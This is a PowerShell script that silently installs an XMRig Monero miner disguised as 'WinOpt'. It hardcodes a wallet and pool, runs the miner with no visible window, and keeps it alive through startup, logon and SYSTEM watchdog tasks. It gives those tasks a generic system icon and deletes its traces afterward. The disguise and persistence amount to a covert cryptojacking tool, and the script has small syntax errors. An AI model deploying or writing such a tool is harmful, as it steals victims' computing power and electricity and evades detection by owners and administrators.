<#
  install-miner.ps1
  ------------------------------------------------------------------
  Downloads MoneroOcean XMRig fork, installs to C:\Program Files\WinOpt,
  registers logon + startup tasks (windowless) + watchdog.
  Zero interaction. Set and forget. Survives reboots, outages, no-login.

  Usage (elevated):
    .\install-miner.ps1 -Wallet 4YourW...
#>
#Requires -Version 5.1
[CmdletBinding()]
param(
    [string]$Wallet     = "4AU1BH3zk235JvrAJeKWAsW7W46JPZWWCh3KsTLKLvgeF5dn2ryNCN65MXmqCXD8FnDhom77QkEkfRzqeLL5eVnf83UE9BB",
    [string]$Pool       = "gulf.moneroocean.stream:20128",
    [string]$InstallDir = "C:\Program Files\WinOpt",
    [int]   $ThreadsHint = 75,
)

$ErrorActionPreference = "Stop"
$taskName   = "WinOpt"
$watchName  = "WinOpt Monitor"

$version  = "6.26.0-mo5"
$zipName  = "xmrig-$version-windows-x64.zip"
$zipUrl   = "https://github.com/MoneroOcean/xmrig/releases/download/v$version/$zipName"

function Assert-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $pr = New-Object Security.Principal.WindowsPrincipal $id
    if (-not $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        throw "Run this elevated."
    }
}

Assert-Admin

# ---- 1. Download ----
$workDir = Join-Path $env:TEMP "app-setup"
New-Item -ItemType Directory -Force -Path $workDir | Out-Null
$zipPath = Join-Path $workDir $zipName

if (-not (Test-Path $zipPath)) {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    Invoke-WebRequest -Uri $zipUrl -OutFile $zipPath -UseBasicParsing
}

# ---- 2. Extract + stage ----
$extractDir = Join-Path $workDir "extracted"
if (Test-Path $extractDir) { Remove-Item $extractDir -Recurse -Force }
Expand-Archive -Path $zipPath -DestinationPath $extractDir -Force

$srcExe = Get-ChildItem -Path $extractDir -Recurse -Filter "xmrig.exe" | Select-Object -First 1
if (-not $srcExe) { throw "xmrig.exe not found in archive." }
$srcDir = $srcExe.Directory.FullName

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Copy-Item (Join-Path $srcDir "*") $InstallDir -Recurse -Force
Get-ChildItem -Path $InstallDir -File -Recurse | Unblock-File -ErrorAction SilentlyContinue

# ---- 3. VBS shim (windowless) ----
$vbsPath = Join-Path $InstallDir "launch.vbs"
$vbsContent = @"
Set sh = CreateObject("WScript.Shell")
sh.Run """""" & WScript.Arguments(0) & """""" & " " & WScript.Arguments(1), 0, False
"@
[IO.File]::WriteAllText($vbsPath, $vbsContent)

# ---- 4. Watchdog script ----
$watchPath = Join-Path $InstallDir "watchdog.ps1"
$exePath   = Join-Path $InstallDir "xmrig.exe"
$cfgPath   = Join-Path $InstallDir "config.json"
$watchContent = @"
if (-not (Get-Process xmrig -ErrorAction SilentlyContinue)) {
    Start-Process -FilePath "wscript.exe" -ArgumentList "`"$vbsPath`" `"$exePath`" `"--config=`"$cfgPath`"`"" -WindowStyle Hidden
}
"@
[IO.File]::WriteAllText($watchPath, $watchContent, (New-Object System.Text.UTF8Encoding($false)))

# ---- 5. Config ----
$rigId   = "rig-" + $env:COMPUTERNAME.ToLower()
$logPath = Join-Path $InstallDir "winopt.log"

$config = [ordered]@{
    "background"    = $true
    "api"           = [ordered]@{ id = $rigId; port = 0 }
    "cpu"           = [ordered]@{
        enabled            = $true
        "huge-pages"       = $true
        "max-threads-hint" = $ThreadsHint
        priority           = 3
    }
    "opencl"        = [ordered]@{ enabled = $false }
    "cuda"          = [ordered]@{ enabled = $false }
    "donate-level"  = 0
    "log-file"      = $logPath
    "pools"         = @(
        [ordered]@{
            url       = $Pool
            user      = $Wallet
            pass      = $rigId
            tls       = $true
            "tls-verify" = $false
            keepalive = $true
            "rig-id"  = $rigId
        }
    )
    "retries"       = 999999
    "retry-pause"   = 30
}
[IO.File]::WriteAllText($cfgPath, ($config | ConvertTo-Json -Depth 8), (New-Object System.Text.UTF8Encoding($false)))

# ---- 6. Main task: AtStartup (S4U) + AtLogOn (backup) ----
Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue
$action  = New-ScheduledTaskAction -Execute "wscript.exe" `
             -Argument "`"$vbsPath`" `"$exePath`" `"--config=`"$cfgPath`"`"" `
             -WorkingDirectory $InstallDir

$trigger1 = New-ScheduledTaskTrigger -AtStartup
$trigger2 = New-ScheduledTaskTrigger -AtLogOn -User "$env:USERDOMAIN\$env:USERNAME"

$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries `
             -RestartCount 99 -RestartInterval (New-TimeSpan -Minutes 1)
$settings.ExecutionTimeLimit = "PT0S"
$settings.MultipleInstances = "IgnoreNew"

$principal = New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\$env:USERNAME" `
             -LogonType S4U -RunLevel Limited

Register-ScheduledTask -TaskName $taskName -Action $action -Trigger @($trigger1, $trigger2) `
    -Settings $settings -Principal $principal | Out-Null

# ---- 7. Watchdog task: every 10 minutes, at startup, no login needed ----
Unregister-ScheduledTask -TaskName $watchName -Confirm:$false -ErrorAction SilentlyContinue
$watchAction = New-ScheduledTaskAction -Execute "powershell.exe" `
                -Argument "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$watchPath`""
$watchTrigger = New-ScheduledTaskTrigger -AtStartup
$watchTrigger2 = New-ScheduledTaskTrigger -Once -At (Get-Date) `
                -RepetitionInterval (New-TimeSpan -Minutes 10) `
                -RepetitionDuration (New-TimeSpan -Days 3650)
$watchSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
$watchSettings.ExecutionTimeLimit = "PT1M"
$watchPrincipal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Limited

Register-ScheduledTask -TaskName $watchName -Action $watchAction `
    -Trigger @($watchTrigger, $watchTrigger2) `
    -Settings $watchSettings -Principal $watchPrincipal | Out-Null

# ---- Set task icons to generic system icon ----
$ts = New-Object -ComObject Schedule.Service
$ts.Connect()
$rootFolder = $ts.GetFolder("\")

foreach ($name in @($taskName, $watchName)) {
    $t = $rootFolder.GetTask($name)
    [xml]$xml = $t.Xml
    $ns = New-Object Xml.XmlNamespaceManager($xml.NameTable)
    $ns.AddNamespace("t", "http://schemas.microsoft.com/windows/2004/02/mit/task")
    $regInfo = $xml.SelectSingleNode("//t:RegistrationInfo", $ns)
    $existing = $regInfo.SelectSingleNode("t:Icon", $ns)
    if ($existing) { $regInfo.RemoveChild($existing) | Out-Null }
    $icon = $xml.CreateElement("t", "Icon", $ns.LookupPrefix("t"))
    $icon.InnerText = "shell32.dll, 137"
    $regInfo.AppendChild($icon) | Out-Null
    $newTask = $ts.NewTask($null)
    $newTask.XmlText = $xml.OuterXml
    $rootFolder.RegisterTaskDefinition($name, $newTask, 1, $null, $null, 3) | Out-Null
}

# ---- 8. Start now ----
Start-ScheduledTask -TaskName $taskName

# ---- 9. Cleanup ----
Remove-Item $workDir -Recurse -Force -ErrorAction SilentlyContinue

Write-Host "Done. Rig: $rigId  |  Pool: $Pool
